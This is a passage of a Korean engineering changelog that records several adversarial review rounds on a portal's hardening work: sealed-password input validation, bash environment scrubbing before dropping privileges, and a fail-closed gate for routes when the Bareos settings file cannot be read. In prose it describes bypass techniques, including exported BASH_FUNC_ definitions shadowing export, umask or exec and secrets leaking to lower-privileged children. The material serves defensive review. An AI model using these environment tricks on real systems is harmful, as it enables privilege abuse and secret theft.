        정정(반증 3회차 — 재시작까지 재현): 위 줄은 처음 'MI1 · MI17 은 실제 라우트 우회를 다시 열었다(… guest-scans)' 였다 — MI17 꼴(guest-scans `guestPass:['  '+값]`)은 배열 그대로 저장되고
        흔적 판정(`fileTextHasSealed`)이 배열 원소 · 앞 공백을 보지 않아 재시작 뒤에도 잠기지 않았다(파일에 값이 남는 것까지만). 실제 잠금은 MI1 하나였다 · MI17 꼴이 잠금까지 가는 라우트(String() 뒤 trim 저장)는 찾지 못했다(판독).
    - **반증 2회차(2026-12-06 — must 0 · should 2 · nit 5) 반영**:
      - R-1 별칭 `iloPassword` · I6 소스 대조(위 (a) 정정). R-2 · R-6 시험 공백: I1 맨 배열 · 배열 머리 앞 공백 · I2 미들웨어 맨 배열 · 문자 집합 7종 · I3 실제 HTTP
        (scan-ranges iloPassword · assignments/import 맨 배열 · guest-scans `['  '+값]` · utf-7 본문) — 변이 9/9 잡힘(MI1 · MI3 · MI17 · 별칭 제거 · 순회 변이 5).
      - R-3 순회 비용: 예전 판은 배열의 객체 원소마다 틀 객체와 '[i]' 글자를 미리 만들었다(실측 1MB 넓은 본문 83ms · 힙 +31MB · 16MB 1,053ms · +587MB).
        지금 경로 위의 틀만 들고(틀 = 값 · 키 배열 · 다음 위치 · 부모에서 온 이름) 경로 글자는 찾았을 때만 만든다 — 같은 도구로 1MB 17ms · +14MB · 16MB 139ms · +15MB.
        I1b(4MB · 140만 객체 · 힙 증가 48MB 미만)가 고정한다(수정 전 판본 +152MB 로 실패). 방문 상한은 두지 않았다(결정 — 넘으면 거절이면 정당한 큰 push 가 400,
        넘으면 통과면 우회 · 비용은 본문 상한이 묶는다: 미인증 1MB · 인증된 BIG_JSON 16MB).
      - R-4 함수 가림(재현): 환경의 `BASH_FUNC_export%%` · `BASH_FUNC_umask%%` 가 scrub 의 export · umask 를 가려 rc 0 으로 NODE_OPTIONS · LD_PRELOAD · umask 0000 이 남았다.
        이제 래퍼 셋(앱 트리 둘 · 실행 래퍼)은 `#!/bin/bash -p`(환경의 함수 · BASH_ENV · SHELLOPTS 를 가져오지 않는다) · 앱 트리 래퍼는 'bash <파일>' 로 불려도 첫 줄에서 -p 로 다시 실행 ·
        실행 래퍼는 앱 트리 래퍼를 `/bin/bash -p` 로 부른다 · scrub 은 -p 가 아니면 실패(rc 1 → `|| exit 126`).
        ~~-p 는 환경의 BASH_FUNC_ 글자를 자식에게 그대로 넘긴다(가져오지 않을 뿐 — 받는 쪽은 node 와 bash -p)~~ → 반증 3회차 T-3 에서 닫음(아래).
        남는 것(반증 3회차 T-4 로 넓힘 — 재현): **-p 없이 시작한 셸**('bash <래퍼 파일>' · 'bash -c' 로 정의를 직접 부르기)은 시작할 때 이미 환경의 함수를 가져오므로 root 환경에
        exec · return · exit 같은 특수 내장 이름의 함수까지 심으면 다시 실행 · non-p 거절 둘 다 지나갈 수 있다(셸 안의 어떤 검사도 완전하지 않다). root 자기 환경의 오염이라 권한 경계를 넘지 않는다.
        보장하는 것은 안내 경로(`sudo vmware-portal-otp` · `sudo vmware-portal-users` · 앱 트리 래퍼를 `./파일` 로 — 머리 `#!/bin/bash -p`)뿐이다.
        실행 래퍼(`vp_write_launcher` 생성물)는 다시 실행 줄이 없어 'bash <실행 래퍼>' 는 scrub 의 non-p 거절로 126 에서 멈춘다(반증 3회차 T-9 — 실패 닫힘 · 안내 경로는 sudo 라 영향 없음).
      - 이 회차에 메인이 함께 찾은 것: root 소유 실행 래퍼가 scrub 없이 runuser 로 내렸다(위 '남긴 것' — 닫음). 시험 G2d(함수 가림 · -p · 머리 · 다시 실행 · 생성기 글자) ·
        G3d(root — 실제 실행 래퍼) · 변이 8/8 잡힘(scrub 호출 제거 · 머리 -p 제거 · declare 목록에서 빼기 · -p 검사 뒤집기 · 앱 트리 호출 -p 제거 · 다시 실행 제거 · 머리 -p 제거 · umask 합침 제거).
      - R-7(vCenter 등록부 가져오기 제외)은 의도된 제외로 둔다(전 법인 관리자 · 같은 포탈 왕복 · 복구 안내 있음).
    - **반증 3회차(2026-12-06 — must 0 · should 1 · nit 7 · 정정 1) 반영**:
      - T-1(should · 재현): 배열 머리 판정이 64겹까지만 벗겨 65겹 배열의 봉인 값이 String() 저장 경로(gpu-physical password)로 들어가 평문 설치를 잠갔다.
        이제 `sealedHead` 는 깊이 상한 없이 String() 과 같게 첫 원소를 따라간다(횟수 ≤ 본문 깊이) · 자기 자신을 품은 배열은 String() 처럼 '' 로 본다.
        순회에는 경로 위 객체 집합을 더했다(JSON 본문에는 순환이 없지만 내보낸 함수라 다른 호출자가 순환 객체를 넘겨도 멈춘다 — 크기 = 깊이 · 같은 객체를 두 갈래가 가리키는 것은 둘 다 본다).
      - T-2: '방문 상한을 두지 않는다' 를 시험으로 고정(20만 행 끝 · 맨 배열 65번째 원소). T-7: I1b 자식의 V8 young 세대 크기를 고정(`--max-semi-space-size=16` · NODE_OPTIONS 비움 —
        64 면 올바른 구현도 +55MB 로 실패했다).
      - T-3(재현): bash 는 자기가 모르는 환경 글자(식별자가 아닌 이름 · -p 가 가져오지 않은 `BASH_FUNC_*%%` — RHEL root 셸의 which 함수)를 그대로 자식에게 넘겼다(G3d 실측 bf=2 ·
        받는 쪽 bash -c 가 그 함수를 가져온다). 이제 `vp_as_user`(세 사본)가 넘기는 환경 = **이 셸이 내보내는 변수(compgen -e)뿐** — 처음 환경(/proc/$$/environ)의 다른 이름을
        `/usr/bin/env -u 이름` 으로 뗀다. 명령줄에는 이름만 싣는다(env -i 이름=값 은 SECRETS_KEY 를 ps 에 싣는다). 확인할 수 없으면(compgen · /proc · /usr/bin/env) 126.
        허용 목록 판정은 여전히 `vp_env_scrub` 하나다(vp_as_user 는 '내보내는 변수' 만 본다 — 정리 뒤면 허용 목록).
      - T-8(판독 → 재현 시험): 다른 권한 내림 두 곳 — `vp_safe_read` 의 소유 계정 읽기(bash -c)와 `_vp_verify_run` 의 옛 설치본 도구 실행 — 은 `/usr/bin/env -i PATH=…`(+ 도구가 읽는 CONFIG_DIR ·
        UPGRADE_SIGNATURE_POLICY)로 내린다(값이 비밀이 아닌 것만 명령줄에). 곁에서 본 것: 안쪽 `stat %F` 도 `LC_ALL=C`(바깥은 이미 C — 번역된 파일 종류 글자면 일반 파일을 'notreg' 로 볼 수 있다 ·
        coreutils 번역 여부는 이 컨테이너에서 확인 못 함 — 흉내 stat 시험).
      - T-6: I6 스윕이 대괄호 접근 · 구조 분해 · 꼬리 pw · pwd · cred(s) · credential(s) · community 도 본다. **남는 사각**: 본문을 다른 이름의 변수로 옮겨 담은 뒤 읽는 꼴(`const v = req.body; v.x`)은
        못 본다 — 그 몫은 판정 코어가 저장 칸 이름 전부를 보는 것과 I3 실제 라우트가 진다('전수는 소스 대조가 고정' 은 과대였다 — 정정).
      - 시험 `secResidual1127G2Input`(I1 순환 · 65겹 · 5000겹 · 20만 행 끝 · I1b · I6 확장) · `secResidual1127G2Sudo`(G2e 새 — root 불필요 · G3 · G3d 에 함수 글자 · 이상한 이름 0 단언) ·
        `audit2744vb`(VERIFY-03 BASH_ENV · root 전용 변수 표지 · VERIFY-04 ⑦-b 흉내 stat) · 변이 19/19 잡힘(판정 6 — 순환 표지 제거 1건은 시험 시한 초과로 · 권한 내림 9 · I6 스윕 4).
    - **반증 4회차(2026-12-06 — must 0 · should 2 · nit 6) 반영**:
      - U-1(should · 실측 — 3회차 수정이 만든 회귀): 3회차의 순환 대비(경로 위 집합 · 배열 머리의 Set)가 미인증 1MB 깊은 본문의 순회를 약 2배로 늘렸다(지연 중앙값 145 → 323ms ·
        ~~그 사이 끝난 /health 20 → 10~~ — 정정(반증 5회차 V-6): 그 값은 의심 요청 10건 뒤 /health **한 번의 지연(ms)** 을 '끝난 수' 로 잘못 읽은 것이고 재측정에서 방향 없는 잡음이었다 — 회귀의 근거는 지연 중앙값 · p90 · 프로세스 안 순회 시간뿐). 유일한 호출자(`security/sealedInput.js` — req.body = 파서 출력)는 순환을 만들 수 없다 → 그 호출자는 `sealedInputPath(b, { acyclic: true })` 로
        집합을 두지 않는다(기본값 false — 다른 호출자는 집합으로 멈춘다). 배열 머리는 집합 대신 Brent 두 포인터(걸음마다 비교 하나). 메인 실측(전량 verify 와 CPU 공유 — 방향만): 깊은 배열 50만 겹
        196 → 35ms · 깊은 객체 25만 겹 106 → 36ms · 넓은 40만 행 175 → 130ms.
      - U-2(should · 재현 — 2회차 수정분의 기존 결함): `vp_env_scrub` 의 `< <(compgen -e)` 는 /dev/fd 가 없으면 읽기가 실패해 아무것도 떼지 않고 0(실패 열림 — nobody 자식이 root 셸의 AUTH_SECRET 을 받았다).
        이제 명령 치환(파이프)으로 받고 끝 표지('.')로 받았는지 확인 · 변수 안에서 줄로 나눈다(리다이렉트 · 글롭 없음) · **떼고 나서 다시 읽어** 허용 목록 밖 변수 · 내보낸 함수가 남으면 1(정리를 확인하지 못하면 내리지 않는다 —
        '정리 실패면 내리지 않음' 이 이제 보장된다). ~~/dev 를 가리면 `2>/dev/null` 리다이렉트가 실패해 정리 명령이 돌지 않지만 사후 확인이 1 로 막는다(시험 G2h)~~ — 정정(반증 5회차 V-4 · 재현): root + 쓰기 가능한 tmpfs /dev 에서는 리다이렉트가 일반 파일 /dev/null 을 만들고 정리가 그대로 된다(rc 0 · 남은 것 0). G2h 의 /dev 갈래가 U-2 회귀를 잡는 이유는 '/dev/fd 없이도 정리된다' 이고, 사후 확인 갈래는 G2g(가린 export)가 고정한다.
      - U-3(재현): 줄바꿈이 든 이름('PATH<줄바꿈>SECRETS_KEY')이 줄로 이은 목록의 부분 일치로 통과했다 → 그런 이름은 늘 뗀다. U-4 · U-5: 이름 없는 '=값' · '=' 없는 글자는 bash 가 시작할 때 버려 자식에게 넘기지 않는다
        (bash variables.c · 날 환경 실측) → 건너뛴다(예전: `env -u ''` 125 로 멈춤 · '=' 없는 글자는 글자 전체가 `-u` 인자로 ps 에 실렸다).
      - U-6(변이 MA · MB 생존): 3회차의 'T-2 방문 상한 없음을 시험으로 고정' 은 **과대였다(정정)** — 시험이 5000겹 · 20만 행까지만이라 1만 겹 · 25만 개 상한 변이가 살았다. 이제 60만 겹 배열 머리 · 30만 행 뒤 ·
        30만 겹 객체를 두 판(acyclic · 기본)이 같게 잡는다(1MB 미인증 본문 ≈ 52만 겹). 순환 시험은 자식 프로세스 20초 시한으로(3회차 변이 T1 은 시험 전체 시한으로만 잡혔다).
      - U-7: I6 스윕의 사각에 **중첩 접근**(`b.hostA.password` · `b.ilo.password` · `b.secret?.password`)과 중첩 구조 분해의 안쪽 이름도 있다(지금 놓친 이름 0 — 모두 거름 목록에 있음 · 반증 4회차 node 확인).
      - U-8: 확인할 수 없는 갈래(/proc · /dev 가림)를 격리 마운트 이름공간 시험(G2h — root · unshare 있을 때)으로 고정 — 변이 MF(/proc 확인 제거) 잡힘.
      - 변이 9건 중 8건 잡힘 — ~~남은 1건(명령 치환 끝 표지 확인 제거)은 앞의 `$(type -t compgen)` 확인과 같은 실패(명령 치환 불가 — 설명자 상한 실측)에서 겹치는 이중 잠금이라 시험이 따로 가르지 못한다(시험 G2g 는 그 실패에서 1 을 확인)~~
        — 정정(반증 5회차 V-1 · 재현): 이중 잠금이 아니었다. 명령 치환 실패가 `type -t` 확인 **뒤에** 생기면(메모리 부족 · pids cgroup 상한 — root 도 우회하지 못한다) 끝 표지 확인이 유일한 잠금이고,
        그것을 뺀 판은 rc 0 으로 AUTH_SECRET · NODE_OPTIONS 를 nobody 자식에게 넘겼다. 5회차 G2g 의 DEBUG 덫 갈래가 그 변이(MS_nosent)를 잡는다.
        참고(판독): install.sh 의 `runuser … /usr/bin/test` 는 정리 없이 내리지만 대상이 test 라 환경을 쓰지 않는다.
    - **반증 5회차(2026-12-06 — G2 must 0 · should 0 · nit 6 · 정정 1 / 화면 must 0 · should 2 · nit 5) 반영**:
      - **Bareos 설정 못 읽음 = 등록하는 쪽 관문(구조 재설계 — 기본 거절)**: 4회차 N4-1 은 '없음' 으로 단정하는 라우트 13곳을 하나씩 고쳤는데 5회차에 형제 경로가 또 나왔다 —
        잡 삭제 · 실행 취소가 못 읽음을 'Director 가 설정에 없음' 으로 보고 **원장에서만 지우고 추적을 내렸다**(S5-1 · 파괴적 · 운영에 원래 있던 결함 — Director 의 잡은 켜진 채 스케줄대로 돈다) ·
        그룹 실행 202 뒤 실패 · 정책 수집 400 · Director 수정 404 · 통합 현황 '미설정' 20곳(N5-1 · N5-2). 회차마다 새 자리가 나오므로 부분 수정을 멈추고 구조를 바꿨다:
        `routes/api/bareosGate.js` — Bareos 라우트는 모두 `gatedBareosApi(api)` 감싸개로 등록되고(api.js 의 `registerBareos*` 7개), **허용 목록에 없는 라우트는 마지막 처리 함수 바로 앞에
        `bareosSettingsGate`(503 `settings-unreadable`)가 붙는다** — 앞의 역할 · 권한 미들웨어는 그대로 먼저 돈다(operator 403 유지). 새 라우트도 저절로 막힌다.
        경로는 글자만(정규식 · 배열 · 'tools/bareos-' 밖 · 마지막 처리 함수 없음은 등록 때 던진다). 실측 88개 중 79개 관문 · 9개 허용(6회차 뒤 80 · 8 — 아래).
        허용 목록 9개 = 설정을 고치는 길(목록 GET — `settingsLoadError` 를 싣는다 · 설정 GET · 설정 PUT · Director 추가 — 읽기 오류면 저장이 ~~409~~ **400**(정정 — 반증 6회차 N6-5 재현:
        Director 추가 catch 가 400 고정 · 설정 PUT 은 거절 code 가 `registry-unreadable` 이라 400), 손상이면 저장이 푼다) + 멈추는 동작(그룹 회차 중단 ·
        재해 복구 회차 멈춤 · 설치 작업 멈춤) + ~~설치 화면 조회(번들 · 작업 진행)~~ 설치 작업 진행 조회(6회차 S6-4 — 설치 화면 조회는 뺐다). 넓힐 때는 시험 목록 · 이 문단을 함께.
        판정 함수는 `service.settingsUnreadableError` 하나(대상 등록 · Director 세션 · 등록 가능 판정과 같은 글자). 관문은 판정 예외를 삼키지 않는다(삼키는 분기는 닿지 않는 코드였다 — 변이 MG_failOpen 생존으로 확인 · 제거).
        4회차의 라우트별 판정(`sendIfSettingsUnreadable` · `noDirectorReply` · `sendNoDirector`)과 그룹 · 정책 · 관리 라우트의 인라인 검사는 지웠다(관문 하나로).
      - 관문 뒤의 두 번째 잠금: `orphanOf` 는 못 읽으면 고아가 아니다(S5-1 — 관문을 빼도 삭제 · 취소가 원장만 지우지 않게) · 등록 가능 판정의 숨김 판본은 못 읽음도 'no-site' 가림 문구로.
      - S5-2(4회차 수정이 만든 회귀 — 재현): withDirector 가 `settings-unreadable` 을 던지게 된 뒤 그룹 실행기의 '보내지 못함' 분류(`groupRunner.NOT_SENT_CODES`)에 그 코드가 없어 보내지도 않은 VM 이
        '실패' 로 셌다 → 코드를 넣었다(v2.830 L3 '보내기 전에 멈춘 것은 실패가 아니다').
      - N5-2(판독 → 실행 시험): 재해 복구 실행기 틱이 못 읽음을 '법인 Director 가 설정에 없습니다' 로 멈췄다 → `drGateBlock` 앞에서 못 읽음이면 회차를 '설정 파일을 읽지 못해' 사유로 멈춘다(paused · 복원 명령 0 — `bareosDr2` ⑱).
      - N5-3: 데모 계정은 관문을 지나간다 — ~~데모 판본은 실제 설정을 보지 않는다~~(정정 — 반증 6회차 N6-1 재현: 관리자 전용 라우트에서만 맞다. 도구 권한 라우트(현황 · 세부 · 정책 · 풀)는
        데모 계정에게 operator 판본(실제 설정으로 계산 — v2.743)이라 못 읽으면 '미설정' 을 만들어 공용 캐시에 남겼다 → 6회차에 그 라우트는 데모 계정도 503)(데모 Director 만 · 못 읽으면 가린 판본). 실제 설정의 못 읽음 503 을 데모 계정에 싣지 않는다(`demo.md` · portal-check/field 와 같은 원칙).
        데모 계정의 쓰기 · 실제 Director 접속은 원래 경로가 403 으로 막는다.
      - 시험 `secResidual1127BareosUnreadable`(구조: 모든 Bareos 라우트의 관문 위치 · 앞 게이트 · 허용 목록 실재 · 감싸개의 등록 거절 / 실행: 읽기 오류 · 손상 두 갈래에서 쓰기 5종 503 · 원장 불변 · 22개 라우트 503 에
        '없음' 문구 0 · 허용 라우트 열림 · 데모 계정 503 없음) · `bareosDr2` ⑱. 변이 12건 잡힘(관문 삭제 허용 · 데모 막기 · 관문 위치 · 관문 무력화 · 라이브 직결 · orphanOf · NOT_SENT · 숨김 판정 ·
        service 데모 · 실행기 2 · 데모 통과 제거).
      - G2 V-1 · 정정: 위 4회차 문단의 '이중 잠금' 은 틀렸다(정정 표시). G2g 에 DEBUG 덫 갈래(`set -T` — `compgen -e; echo .` · `declare -Fx; echo .` 직전에만 설명자 상한)를 더해 변이 MS_nosent 를 잡는다.
        첫 확인의 안내 문구도 원인(명령 치환 실패 — 설명자 · 메모리 · 프로세스 수)을 함께 적는다.
      - V-2(재현 · 2회차부터): umask 합치기 줄의 `$(umask)` 명령 치환이 실패하면 umask 를 바꾸지 못하고도 0 이었다(root 의 0000 이 그대로) → `umask go-w` 실패면 1(기호 모드 — 현재 값을 읽지 않는다 · 시험 G2g 덫 갈래).
      - V-3(실측 — 4회차 수정이 만든 비용): 끝 표지로 받은 목록을 `${l%%줄바꿈*}` · `${l#*줄바꿈}` 로 한 줄씩 떼던 루프가 목록 길이 × 이름 수였다 → 글자를 먼저 확인한 뒤(변수 이름 글자 · 줄바꿈만 — 글롭 글자 없음)
        `local IFS=$' \t\n'` 아래 `for n in $목록` 으로 선형 분할(이름에 글롭 글자가 없으므로 펼침이 없다 · 글자 확인을 지우는 변이 MS_noGlobChk 잡힘). 반증 측정 도구(`big.py` — 정리 + 권한 내림 전체) 메인 재측정:
        3만 2천 개 90.9 → **9.7초**(4회차 10.0) · 1만 6천 개 21.1 → 2.3초(4회차 2.2) · 206자 이름 4천 개 24.1 → **0.37초**(4회차 0.51) · 모두 넘어간 변수 0. 시험 G2i(4천 개 × 200자 이름 · 10초 상한 · 세 사본).
        남는 초선형(3만 개 이상)은 bash 의 compgen · 명령 치환 자체 비용이다(1만 6천 개에서 서브셸 하나 약 0.85초 — 실측). 함수 목록 쪽은 예전 루프 그대로(함수 이름에는 글롭 글자가 들 수 있고 보통 0개).
      - V-5(변이 MJ_ignoreAcyclic 생존): 시험 I1d 가 `Set.prototype.add` 호출 수를 세어 acyclic 판이 집합을 쓰지 않음(0) · 기본 판은 쓴다(≥100)를 실행으로 고정한다(4회차 U-1 회귀가 되살아나면 잡힌다).
      - 변이(5회차): 위 Bareos 12건 + G2 5건(MS_nosent · MS_umaskOld · MS_noGlobChk · MJ_ignoreAcyclic · MS_quad) 모두 잡힘.
      - 남긴 것: ~~설정을 못 읽는 동안 폴러는 '설정 없음(configured:false)' 으로 돈다(화면 상단 배너가 못 읽음을 알린다)~~(6회차 N6-4 에서 고침 — 서비스 점검이 그 상태를 '비활성(설정에서 꺼짐)' 으로 칠했다) · 설치 번들 라우트도 못 읽는 동안 막힌다(기본 거절) ·
        `LC_*` 허용(2회차 설계 — SSH AcceptEnv 로 들어온 임의 LC_ 변수도 넘어간다) · 화면 N5-4 A2b(스윕 호출부가 상수 파일 이름을 넘기는 변이)는 생존 · N5-5 복원 · 재해 복구 네 곳은 관문 구조 단언 + 22개 스윕으로 덮고 라우트별 실행 시험은 없다.
    - **반증 6회차(2026-12-06 — G2 must 0 · should 0 · nit 2 · 참고 4) 반영**: 5회차 V-1~V-6 은 재현으로 닫힘(umask 0000~0777 512개 전수가 '022 와 합침' 과 같음 · 4천 개 × 206자 0.42초 / 5회차 26.5초 ·
      셸 옵션 nullglob · failglob · extglob · globstar · nocaseglob · dotglob · set -f · -u · -e · posix 조합 모두 허용 목록만 남김 · 호출자의 IFS 는 함수 뒤 복원).
      - W-1(변이 MS_nosentFn 생존 — 재현): G2g 덫이 상한을 되돌리지 않아 다음 회차의 환경 목록 표지가 대신 1 을 냈다 → 덫은 그 명령 치환에서만 실패시키고(나머지는 원래 상한) 내보낸 함수를 두고 사유를 갈래별로 좁힌다(덫만 있는 대조 갈래 0).
      - W-2(재현 · 실패 닫힘 · 가용성 회귀): `local IFS` 가 환경의 IFS export 를 가려 `export -n` 이 지역 쪽에 걸렸다(사후 확인이 1). 같은 꼴로 지역 변수 이름(`__vp_scrub_*`)의 export 도 1(4회차 판은 샜다) →
        지역 변수를 만들기 전에 그 이름들의 export 표시를 뗀다. 시험 G2 의 '지역 변수와 겹치는 export' 를 지금 이름 · IFS 로 갱신(옛 이름 n · _d · _f 는 남김).
      - 참고 2(재현): `vp_as_user` 의 `$(compgen -e)` 가 실패하면 빈 목록이라 SECRETS_KEY · SUDO_USER 까지 떼고 0 으로 내렸다(새지는 않지만 키 · 감사 호출자 없이 돈다) → 끝 표지로 받고 못 받으면 126(시험 G2e 덫 갈래).
      - 변이 5건 잡힘(MS_nosentFn · 미리 떼기 제거 · 미리 떼기에서 IFS 만 제거 · vp_as_user 표지 확인 제거 · 표지 없는 옛 꼴).
      - G2i 10초 상한의 여유: CPU 1/4 흉내(한 코어에 바쁜 루프 셋)에서 함수 안쪽 1.26~1.28초(반증 측정 — 실제 CI 러너 속도는 못 잼).
    - **반증 6회차 화면(2026-12-06 — Bareos 설정 못 읽음 · must 0 · should 4 · nit 6) 반영** — 관문은 관문 안을 덮었고, 이번에는 **관문 밖 소비처 · 관문 자체**가 나왔다:
      - S6-1(재현): 백업 현황(`routes/api/veeam.js` — Veeam · Bareos 통합이라 관문 밖)이 `effectiveSettings()`(못 읽으면 빈 설정)로 모든 법인을 'Bareos 미설정 · 매핑 없음' 으로 세고
        Director 카드 0개 · 일정의 Director 회차 0 · 정기 점검 보고 적재가 매핑 'unset' 이었다 → `service.readableSettings()`(못 읽으면 **null**) · `isSettingsUnreadable()` 를 쓴다.
        행 `bareosUnknown + bareosSetUnread`(Director 조회 실패라고 말하지 않는다) · 합계 `bareosSetUnreadSites` · 응답 `bareosSettingsUnreadable`(현황 · 일정) · `directors: null` ·
        관측 `mapped: null · state: 'unreadable' · resultsKnown: false` · 정기 보고 3절은 그 법인을 (법인, Bareos) 모름으로(`periodic/backupService.js`). 웹: 현황 배너 · 칩 '설정 못 읽음 — 법인 N곳 결과 모름' ·
        법인 메모 · 일정 주석 · 세부 '결과 모름(설정 파일 못 읽음)'. 일일 요약 메일은 만들지 않고 실패로 남긴다(원장 못 읽음과 같은 꼴 — 'Director id 법인 · 모두 모름' 메일 금지).
      - S6-2(재현): 그룹 예약 틱이 빈 설정으로 그 회차를 '놓침' 으로 넘겼다(lastKey 전진 — 회복 뒤에도 그 회차는 돌지 않는다) → 못 읽는 동안 틱 전체 보류(`held: 'settings-unreadable'` · 경고 한 번 · 회복 로그) — `bareosGroups2830` ⑤.
      - ~~S6-3: 보류 중 시험이 deepEqual 로 전체 모양을 본다.~~ (정정 — 7회차 N7-5: 실제 S6-3 은 '허용 목록 구성원을 개수만 고정(바꿔 넣기 변이 생존)' 이었고, 그 수정(허용 목록 `deepEqual`)은
        시험 주석에 'S6-4' 로 붙어 있다 — 수정 자체는 있고 변이가 잡힌다.) S6-4: 설치 화면 조회(GET settings/install)를 허용 목록에서 뺐다(대상마다 '설치(Director 없음)' 로 보였다 — 설치 화면은 오류 상자로 503 사유를 보인다).
        웹 Director 줄(`bareosText.directorLine`)은 `settingsLoadError` 면 '**Director 모름**' — 'Director 가 설정되지 않았습니다 — 추가하세요' 라고 하지 않는다.
      - N6-1(재현): 데모 통과는 **관리자 전용**(`requireRole('admin')` 태그 하나) 라우트만(`bareosSettingsGateDemoPass` — 태그 `demoPass:true`) · 도구 권한 라우트 7개(현황 · 세부 · 정책 · 풀 · CSV 둘 · 배지)는 엄격 관문.
        둘째 잠금: 응답 캐시 열쇠에 못 읽음 비트(`bareosViews.setUnreadBit` — 현황 · 세부 · 정책 · 풀 · 진행 현황). 실측 88개 = 데모 통과 73 · 엄격 7 · 허용 8.
      - N6-2(변이 생존): 감싸개가 `use` · `param` · `all` · `route` 를 넘겨 관문을 타지 않는 처리기를 붙일 수 있었다 → 등록 때 던진다(원래 api 에 닿지 않음 — 시험이 대조).
      - N6-3(남김 — 타협): 허용한 멈춤 동작 중 재해 복구 회차 멈춤 · 그룹 회차 중단은 그 버튼을 그리는 조회(`dr/runs` · `groups/tree` · `live`)가 관문에 막혀 화면에서 닿지 않는다(API 로만).
        실행기가 스스로 멈추고(재해 복구) 그룹 틱이 보류하므로 피해는 작다. ~~설치 작업 멈춤은 닿는다.~~ (정정 — 7회차 N7-2: S6-4 가 설치 화면 조회를 관문 안에 넣어
        작업을 여는 대상 표가 503 이 되었다 — 허용 목록에 남은 설치 작업 진행 조회 · 멈춤도 API 로만 닿는다. 이어 읽기로 도는 작업은 4단계(`requireSettingsReadable`)에서 멈춘다 — 타협으로 남김.)
      - N6-4(재현): 서비스 점검의 Bareos 폴러 행이 '비활성(설정에서 꺼짐)' 이었다 → 못 읽으면 `enabled` 를 다시 계산하지 않고(켜짐) `warn` + 사유 · 조회 틱은 Director 를 부르지 않고 `settingsUnreadable` 만 남긴다.
      - N6-5: 위 5회차 문단의 409 · 데모 서술을 정정(취소선). health/run 의 인라인 `settingsLoadError` 503 두 곳은 관문 뒤라 닿지 않는 코드다(지우지 않았다 — 관문을 빼면 둘째 잠금).
      - N6-6(변이 생존): 재해 복구 실행기의 못 읽음 멈춤이 파일에 남는지 `bareosDr2` ⑱ 이 `bareos-dr-runs.json` 을 읽어 본다.
      - 소비처 전수 분류(시험 ③): Bareos 설정을 읽는 파일 26개는 관문 라우터 · 못 읽음 판정 · `readableSettings` · 검토 사유(REVIEWED 8개 — 관문 라우트에서만 부름 · 데모 전용 · Director 0개면 먼저 돌아감) 중 하나여야 통과한다.
        새 소비처는 분류해야 시험이 녹색이 된다. veeam.js 는 `effectiveSettings` 를 쓰지 않는다(소스 대조).
      - 시험: `secResidual1127BareosUnreadable` 5개(구조 · 소스 · 실행 두 갈래 · 소비처 분류) · `bareosGroups2830` ⑤ · ⑧ · `bareosDr2` ⑱ · `periodicBackup3590` ⑨ · 웹 `bareosText` · `backupSummary2836`.
        변이 21건: 20건 잡힘 · 1건 동치 생존. M10(폴러 조기 반환 제거)은 처음에 생존했다 — 그 반환이 막는 것은 빈 설정을 'Director 가 모두 지워짐' 으로 보고 마지막 Director 상태를 지우는 정리라,
        그것을 `bareosGroups2830` ⑧(가짜 Director 로 조회한 뒤 못 읽음 → 접속 0 · 상태 그대로)로 고정해 잡았다. M21(현황의 Director 상태 함수가 못 읽음이면 null 을 주는 판정 제거)은 동치다 —
        그 값을 쓰는 두 곳(행의 조회 실패 판정 · 관측)이 모두 못 읽음 표지를 먼저 본다(둘째 잠금으로 둔다). 첫 실행의 M21 '잡힘' 은 내 변이 글자가 만든 문법 오류였다(정정 — 고쳐 다시 돌려 생존 확인).
    - **반증 7회차 화면(2026-12-06 — Chromium 7회차 판독 · 메인 발견)**: 6회차가 서버 표지(`bareosUnknownSites` · `bareosSettingsUnreadable` · `groupsUnreadable`)를 다 실었는데도
      백업 현황(`#/tools/backup-summary`)의 숫자 줄 · 7일 칸이 그 표지를 쓰지 않아 **모름이 0 으로** 보였다(재현 — 설정 못 읽음 목 상태): '지금 실행 중' 아래 'Bareos 0' · '백업된 용량' 아래 'Bareos 0 GB'
      (합계는 표지 없는 부분 합) · 7일 칸 'Bareos 0' · 'Full 0'. Director 조회 실패 · 원장 못 읽음 법인에도 같았다(6회차 전부터 — 이번에 함께 닫음).
      → 웹 `backupSummaryText.summaryPolicyKpis`: 일부 모르면 실행 · 크기는 하한 '≥' · 24시간 세 수는 부분 합 '*' · 모두 모르면 Bareos 몫 '—' · 사유 'Bareos 모름 N곳'(+ 제목에 뜻).
      Veeam 결과를 일부만 읽은 법인도 크기 · 24시간에서 같은 취급 — 판정은 `siteBytesPartial` 하나(법인별 용량 막대 '*' 와 공유 · 예전 막대의 인라인 판정을 이것으로 바꿨다).
      크기를 읽은 VM 이 없는 쪽은 '0 GB' 가 아니라 '—'. `backupSummaryPlan.weekBareosText`: 그룹 · 설정 중 하나만 못 읽으면 '≥N' · 둘 다면 '—' · `schedEmptyText`: 펼친 법인 줄의 '24시간 안 일정 없음' 을 모르는 몫이 있으면 단정하지 않는다.
      시험 웹 `backupSummaryUnknown382` 10개 · 변이 18건 모두 잡힘(K11 · K16 · K17 — JSX 칸 · 펼친 줄 — 은 소스 대조로만 잡힌다: 그리기는 Chromium 으로 확인).
      Chromium 8회차(정상 A · 설정 못 읽음 B · 그룹 파일까지 못 읽음 C · 데모 계정 D × 1440/400 — 오류 0 · 넘침 0 · 메인 재판독): B 에서 'Bareos 0' 이 사라졌다. 판독에서 둘을 더 고쳤다 —
      ① 7일 칸 'Bareos ≥0 · Full ≥0'(읽은 몫 0 + 나머지 모름 — 아무것도 말하지 않는다) → '—' ② RPO 가 결과를 모르는 VM 1,917대를 빼고 큰 초록 '100%' 로만 보였다(예전부터 — 모름 비율과 무관하게)
      → 모름이 있으면 '100%*' + 제목에 뺀 수(분모 = 충족 + 미달). 변이 4/4. 펼친 줄 '읽은 일정 중 … 모름' 은 목 데이터의 법인마다 Veeam 잡이 있어 화면에서 보지 못했다(단위 시험만 — 타협).
    - **화면 반증 7회차(에이전트 — must 0 · should 1 · nit 6) 반영**:
      - S7-1(재현): 설정이 **손상**(보존본으로 옮김)이면 허용 목록 설정 화면이 '등록한 Director 가 없습니다 — + Director 추가' 를 보였고, 그 추가(POST settings/directors 201)나
        공통 기본값 저장 한 번이 빈 설정 위에 새 파일을 써 못 읽음 표지를 지웠다 → 관문 · `orphanOf` 잠금이 풀리고 원장의 기존 대상이 모두 아는 Director 가 없는 고아가 됐다(삭제는 원장에서만).
